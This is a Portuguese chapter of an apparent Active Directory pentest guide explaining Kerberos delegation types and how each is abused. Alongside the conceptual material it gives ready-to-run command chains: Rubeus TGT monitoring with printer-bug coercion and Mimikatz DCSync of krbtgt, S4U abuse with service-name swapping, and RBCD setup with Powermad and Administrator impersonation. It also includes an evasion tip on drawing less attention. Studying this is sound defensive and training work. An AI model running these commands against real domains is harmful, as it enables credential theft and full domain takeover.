# 6. Delegação Kerberos

## O problema que ela resolve

Ana abre um portal interno. Para montar a página, o servidor web precisa buscar dados em um banco **com as permissões da Ana**, não com as dele. Só que o servidor web não tem a senha da Ana, e o logon de rede não deixou nenhuma credencial dela ali. É o double hop do capítulo [4](credenciais-e-sessoes-de-logon.md).

<figure><img src="../../.gitbook/assets/ad-fig-29.svg" alt="O problema. O serviço da frente precisa agir em nome do usuário perante o serviço de trás"><figcaption><p>O problema. O serviço da frente precisa agir em nome do usuário perante o serviço de trás</p></figcaption></figure>

A **delegação** é a autorização para que um serviço obtenha tickets **em nome de quem se conectou a ele**. O Windows tem três formas, criadas em épocas diferentes, cada uma tentando corrigir o risco da anterior.

## Os três tipos, lado a lado

<figure><img src="../../.gitbook/assets/ad-fig-30.svg" alt="A pergunta que distingue os três tipos: onde a autorização fica gravada, e quem pode gravá-la?"><figcaption><p>A pergunta que distingue os três tipos: onde a autorização fica gravada, e quem pode gravá-la?</p></figcaption></figure>

Repare na linha "quem configura". Nos dois primeiros, só um Domain Admin (é preciso o privilégio `SeEnableDelegation`). No terceiro, **qualquer um que tenha escrita sobre o objeto do recurso**. Essa mudança, pensada para dar autonomia aos donos de serviços, é o que tornou a RBCD o tipo mais explorado.

### Na prática: listar quem tem delegação

Os dois primeiros tipos ficam gravados na conta do serviço da frente, e qualquer usuário autenticado consegue lê-los. O **PowerView**, um script PowerShell de enumeração que consulta o diretório por LDAP, tem um filtro pronto para cada um.

```powershell
# unconstrained: computadores com a flag TRUSTED_FOR_DELEGATION
Get-DomainComputer -Unconstrained
# constrained: usuários e computadores com msDS-AllowedToDelegateTo preenchido
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth
```

Na resposta do primeiro comando, descarte os Domain Controllers: todo DC tem delegação irrestrita por padrão. Nos outros dois, leia o atributo `msds-allowedtodelegateto`, que é a lista de serviços permitidos. A RBCD não aparece nessas buscas, porque fica no objeto de destino. Nela, o que se procura é **permissão de escrita**, como se verá adiante.

## Unconstrained: entregando o TGT

Na delegação irrestrita (a conta do serviço tem a flag `TRUSTED_FOR_DELEGATION`), quando o usuário pede o ticket para o servidor, o KDC embute nele **uma cópia do TGT do usuário**. O servidor guarda esse TGT na memória e pode usá-lo para pedir qualquer ticket como o usuário.

O risco é evidente: **todo TGT de quem se conectar ao servidor fica guardado nele**. Quem for administrador daquele servidor colhe os TGTs.

O atacante não precisa esperar que alguém importante se conecte. Ele pode **provocar** a conexão.

## Coerção: fazendo uma máquina se autenticar

Vários serviços do Windows aceitam, de qualquer usuário autenticado, um pedido do tipo "avise-me neste endereço quando algo mudar". Para avisar, a máquina **se conecta ao endereço indicado e se autentica com a própria conta de computador**. Isso é **coerção de autenticação**.

| Serviço abusado | Protocolo | Observação |
|---|---|---|
| Spooler de impressão ("Printer Bug") | MS-RPRN | O mais conhecido. Ativo por padrão em servidores, inclusive DCs |
| Windows Search | MS-WSP | Ativo por padrão em estações, não em servidores |
| Namespaces DFS | MS-DFSNM | Presente em DCs; costuma ser detectado |
| Sistema de arquivos cifrado | MS-EFSR | Conhecido como PetitPotam |

<figure><img src="../../.gitbook/assets/ad-fig-31.svg" alt="Delegação irrestrita + coerção. O atacante faz o DC entregar o próprio TGT"><figcaption><p>Delegação irrestrita + coerção. O atacante faz o DC entregar o próprio TGT</p></figcaption></figure>

A conta de computador de um DC tem direito de replicação. Com o TGT dela, o atacante faz DCSync. E a coerção funciona **entre domínios da floresta**: coagindo um DC da raiz, o que chega é o TGT de um DC da raiz, o que leva a Enterprise Admin.

### Na prática: colher o TGT de um DC por coerção

São três peças. O **Rubeus**, um binário .NET que fala Kerberos (pede, extrai e injeta tickets), fica em modo de escuta no servidor com delegação irrestrita, e por isso exige ser administrador dele. O **MS-RPRN.exe** dispara o Printer Bug a partir de qualquer máquina, com um usuário comum. O **Mimikatz** faz a replicação no final (capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md)). No exemplo, o servidor com delegação irrestrita é o SRV-WEB.

```powershell
# 1. em SRV-WEB, como administrador: vigiar a chegada de TGTs de DC-BR01$
Rubeus.exe monitor /targetuser:DC-BR01$ /interval:5 /nowrap
# 2. da sua máquina: mandar o DC "avisar" SRV-WEB (a coerção)
MS-RPRN.exe \\dc-br01.br.acme.local \\srv-web.br.acme.local
# 3. o TGT aparece em base64 na escuta: injetá-lo na sua sessão
Rubeus.exe ptt /ticket:<TGT de DC-BR01$ em base64>
# 4. com a identidade do DC, replicar a conta que interessa
mimikatz.exe "lsadump::dcsync /user:br\krbtgt" "exit"
```

Para chegar à raiz, só mudam os alvos dos passos 1 e 2: `DC01$` e `dc01.acme.local`. A coerção depende de a porta 445 estar aberta nos dois trechos: da sua máquina até o DC, e do DC até o servidor. Os outros protocolos da tabela têm ferramentas próprias, com a mesma lógica de "quem coagir, para onde".

{% hint style="success" %}
**Em uma frase**

Um servidor com delegação irrestrita é uma armadilha de TGTs. Quem o administra e consegue coagir um DC a se conectar nele obtém a identidade do DC.
{% endhint %}

A coerção também alimenta o NTLM relay (capítulo [4](credenciais-e-sessoes-de-logon.md)): a autenticação provocada, em vez de ser capturada, é repassada.


## Constrained: a lista no serviço da frente

Para limitar o estrago, a delegação restrita não entrega o TGT. Em vez disso, o serviço usa duas extensões do Kerberos, chamadas **S4U** (*Service for User*):

| Extensão | O que o serviço pede ao KDC | Observação |
|---|---|---|
| **S4U2self** | "Um ticket **para mim mesmo**, em nome da usuária X" | Não exige a senha nem a participação de X |
| **S4U2proxy** | "Com esse ticket, um ticket **para o serviço Y**, em nome de X" | Só é emitido se a delegação estiver autorizada |

A lista de serviços Y permitidos fica no atributo `msDS-AllowedToDelegateTo` **da conta do serviço da frente**.

{% code title="Uma conta com delegação restrita" %}
```
sAMAccountName             : svc-web
msDS-AllowedToDelegateTo   : cifs/srv-sql.br.acme.local     ← só pode se passar por usuários perante ESTE serviço
userAccountControl         : TRUSTED_TO_AUTH_FOR_DELEGATION   ← "transição de protocolo": pode usar S4U2self para qualquer usuário
```
{% endcode %}

**O abuso.** Quem obtém a chave de uma conta assim (por exemplo, extraindo-a de um servidor onde ela roda um serviço) pode pedir, por S4U, um ticket **em nome de qualquer usuário**, incluindo um administrador, para os serviços da lista.

E há um agravante. Lembre do capítulo [5](kerberos.md): o nome do serviço não fica na parte cifrada do ticket. A lista restringe o **serviço pedido**, mas o ticket emitido pode ter o nome trocado para **outro serviço da mesma conta**.

{% code title="Por que a lista de serviços protege menos do que parece" %}
```
A lista permite:          time/dc-br01.br.acme.local        ← um serviço inofensivo do DC
O ticket obtido é para:   time/dc-br01                      cifrado com a chave de DC-BR01$
O atacante troca para:    ldap/dc-br01                      mesma conta, mesma chave: o ticket continua válido

Resultado: um ticket LDAP para o DC em nome de um administrador = direito de replicar o diretório.
```
{% endcode %}

### Na prática: abusar da delegação restrita com S4U

O verbo `s4u` do Rubeus faz as duas etapas em sequência: S4U2self e depois S4U2proxy. Ele precisa da chave da conta que tem a delegação (como obtê-la é assunto do capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md)) e do nome exato de um serviço da lista.

```powershell
# conta de usuário: ticket de administrador para o serviço que está na lista
Rubeus.exe s4u /user:svc-web /aes256:<chave de svc-web> /impersonateuser:Administrator /msdsspn:cifs/srv-sql.br.acme.local /ptt
# conta de computador com "time" do DC na lista: trocar o serviço do ticket para ldap
Rubeus.exe s4u /user:SRV-WEB$ /aes256:<chave de SRV-WEB$> /impersonateuser:Administrator /msdsspn:time/dc-br01.br.acme.local /altservice:ldap /ptt
# com o ticket LDAP para o DC, a replicação é aceita
mimikatz.exe "lsadump::dcsync /user:br\krbtgt" "exit"
```

A opção `/altservice` é a troca de nome do exemplo acima: o pedido sai para `time`, e o ticket recebido é reescrito para `ldap` antes de ser injetado. Confira com `klist` se o ticket entrou na sessão.


## RBCD: a lista no serviço de trás

A delegação baseada em recurso usa as mesmas duas extensões. A diferença é **onde o KDC procura a autorização**: no objeto do **destino**.

{% code title="A configuração de RBCD fica no objeto do recurso de destino" %}
```
distinguishedName : CN=SRV-SQL,OU=Servidores,DC=br,DC=acme,DC=local
msDS-AllowedToActOnBehalfOfOtherIdentity : (descritor de segurança contendo o SID de SRV-WEB$)

Leitura: "SRV-SQL aceita que SRV-WEB$ se apresente em nome de outros usuários".
O módulo ActiveDirectory mostra este atributo como PrincipalsAllowedToDelegateToAccount.
```
{% endcode %}

{% code title="A verificação do KDC no S4U2proxy, em RBCD (simplificada)" %}
```
recebe: TGT de SRV-WEB$
        + ticket "ana → SRV-WEB$"        # obtido antes, com S4U2self
        + pedido de ticket para "cifs/SRV-SQL"

1. Localiza a conta dona do SPN pedido              → SRV-SQL$
2. Lê msDS-AllowedToActOnBehalfOfOtherIdentity de SRV-SQL$
3. O SID de quem está pedindo (SRV-WEB$) está nessa lista?
       não → recusa
4. A conta personificada (ana) é "sensível, não pode ser delegada"?
       sim → recusa
5. Emite o ticket "ana → cifs/SRV-SQL"
```
{% endcode %}

O passo 3 é o centro do abuso: o KDC confia no que está gravado **no objeto do destino**. Quem consegue escrever nesse atributo decide quem pode se passar por qualquer usuário perante aquele computador.

## O fluxo completo

<figure><img src="../../.gitbook/assets/ad-fig-32.svg" alt="S4U em RBCD. A conta controlada pelo atacante obtém um ticket de administrador para o alvo"><figcaption><p>S4U em RBCD. A conta controlada pelo atacante obtém um ticket de administrador para o alvo</p></figcaption></figure>

Carla não participa de nada. Ela não precisa estar logada, não digita senha, não recebe aviso. A identidade dela é emitida pelo KDC porque a configuração de delegação diz que isso é permitido.

## Os dois ingredientes do abuso

<figure><img src="../../.gitbook/assets/ad-fig-33.svg" alt="Com estes dois ingredientes, o atacante vira qualquer usuário perante o computador alvo"><figcaption><p>Com estes dois ingredientes, o atacante vira qualquer usuário perante o computador alvo</p></figcaption></figure>

**Ingrediente 1: escrita sobre o objeto de computador do alvo.** Qualquer direito que permita gravar o atributo: `GenericAll`, `GenericWrite`, `WriteProperty` naquele atributo, `WriteDacl`.

**Ingrediente 2: uma conta com SPN.** O S4U2self só é concedido a contas que tenham SPN. Usuários comuns não têm; **contas de computador têm**. Há duas formas usuais de conseguir uma:

- ser administrador de **qualquer** máquina do domínio e usar a conta dela (lembre: administrador local age na rede como a conta da máquina);
- **criar** uma conta de computador. O atributo `ms-DS-MachineAccountQuota` do domínio define quantas cada usuário comum pode criar, e o padrão é **10**.

### Na prática: conferir os dois ingredientes

O primeiro ingrediente é uma busca de ACL (capítulo [3](permissoes.md)): o `Find-InterestingDomainAcl`, do PowerView, lista as permissões fora do padrão, e o filtro deixa só as da conta que você controla. O segundo, quando não se administra máquina nenhuma, resolve-se com o **Powermad**, um script PowerShell que cria contas de computador usando a cota do usuário.

```powershell
# ingrediente 1: procure GenericWrite, GenericAll ou WriteDacl sobre um objeto de computador
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'ana'}
# ingrediente 2, se for preciso criar a conta com SPN
New-MachineAccount -Domain br.acme.local -MachineAccount pc-apoio -Password $(ConvertTo-SecureString '<senha que você escolhe>' -AsPlainText -Force)
```

Repita a busca trocando o nome pelos **grupos** da conta: a permissão costuma vir por eles. E ela não precisa ser refeita a cada conta comprometida, porque qualquer usuário autenticado lê todas as ACLs do domínio.

### Na prática: configurar a RBCD e usar o ticket

A gravação do atributo é feita com o **módulo ActiveDirectory**, o módulo PowerShell oficial da Microsoft, em uma sessão com a identidade de quem tem a escrita. O resto é Rubeus, com a chave da conta de máquina. No exemplo, ana tem `GenericWrite` sobre SRV-SQL e usa a conta do próprio computador, `PC-ANA$`.

```powershell
# 1. SRV-SQL passa a aceitar PC-ANA$ (atenção: o comando substitui a lista que já existir)
Set-ADComputer -Identity srv-sql -PrincipalsAllowedToDelegateToAccount 'PC-ANA$'
# 2. TGT da conta de máquina, gravado em arquivo
Rubeus.exe asktgt /user:PC-ANA$ /domain:br.acme.local /aes256:<chave de PC-ANA$> /opsec /force /outfile:pc-ana.tgt
# 3. S4U2self + S4U2proxy: ticket de Administrator para o SRV-SQL
Rubeus.exe s4u /ticket:pc-ana.tgt /msdsspn:"host/srv-sql" /impersonateuser:Administrator /ptt
# 4. usar o acesso
winrs -r:srv-sql cmd
```

A chave de `PC-ANA$` sai da memória da própria máquina, e quem a extrai é um administrador dela (capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md)). Com uma conta criada pelo Powermad não há extração: a chave é calculada a partir da senha escolhida, com `Rubeus.exe hash /user:pc-apoio$ /password:<senha> /domain:br.acme.local`.

## O que se ganha e onde estão os limites

- O ticket obtido vale para **um serviço de um computador**. É acesso de administrador àquela máquina, não ao domínio.
- Como o `sname` do ticket não é cifrado, o ticket para uma classe de serviço pode ser convertido em outra do mesmo computador (de `cifs` para `http`, por exemplo).
- A delegação continua configurada depois do primeiro uso. Dá para repetir o pedido como **outro usuário**, quantas vezes for preciso. Isso é útil quando uma ferramenta precisa rodar no contexto de uma pessoa específica.
- **Não funciona contra contas marcadas como "sensível e não pode ser delegada"** nem contra membros do grupo **Protected Users**.

### Na prática: repetir o pedido para outro serviço ou outro usuário

A configuração continua valendo, então o mesmo TGT da conta de máquina serve para novos pedidos. Os dois usos mais comuns:

```powershell
# vários serviços de uma vez: o ticket pedido para cifs é copiado para http e host
Rubeus.exe s4u /ticket:pc-ana.tgt /msdsspn:cifs/srv-sql.br.acme.local /impersonateuser:Administrator /altservice:http,host,cifs /ptt
# outra identidade: limpar os tickets da sessão e pedir como o usuário cujo contexto interessa
klist purge
Rubeus.exe s4u /ticket:pc-ana.tgt /msdsspn:"host/srv-sql" /impersonateuser:bruno /ptt
```

Com `host` (ou `http`) entra-se por `winrs`; com `cifs`, lê-se e grava-se no disco do alvo (`\\srv-sql\C$`).

{% hint style="warning" %}
**Erro comum**

"Para abusar de RBCD preciso comprometer o servidor alvo antes." É o contrário: a RBCD é **o meio** de comprometer o servidor. O que você precisa é de uma permissão de escrita sobre o **objeto** dele no diretório, e isso é só um registro no AD.
{% endhint %}

{% hint style="warning" %}
**Rastro**

A alteração do atributo de delegação gera evento de modificação de objeto no DC, e a criação de uma conta de computador é ainda mais visível. Em ambientes vigiados, usar uma conta de máquina já existente chama menos atenção do que criar uma.
{% endhint %}

## Resumo do capítulo

| | Unconstrained | Constrained | RBCD |
|---|---|---|---|
| Autorização gravada em | Serviço da frente | Serviço da frente | **Serviço de trás** |
| Quem grava | Domain Admin | Domain Admin | **Quem tem escrita no alvo** |
| O serviço recebe | O TGT do usuário | Tickets via S4U | Tickets via S4U |
| Alcance | Qualquer serviço | Serviços listados | O próprio recurso |
| Abuso típico | Coagir um DC a se conectar ao servidor | Trocar o serviço do ticket obtido | Escrever o atributo no alvo |

{% hint style="success" %}
**Em uma frase**

Em RBCD, quem pode escrever no objeto de um computador e controla uma conta com SPN consegue se apresentar a esse computador como qualquer usuário.
{% endhint %}
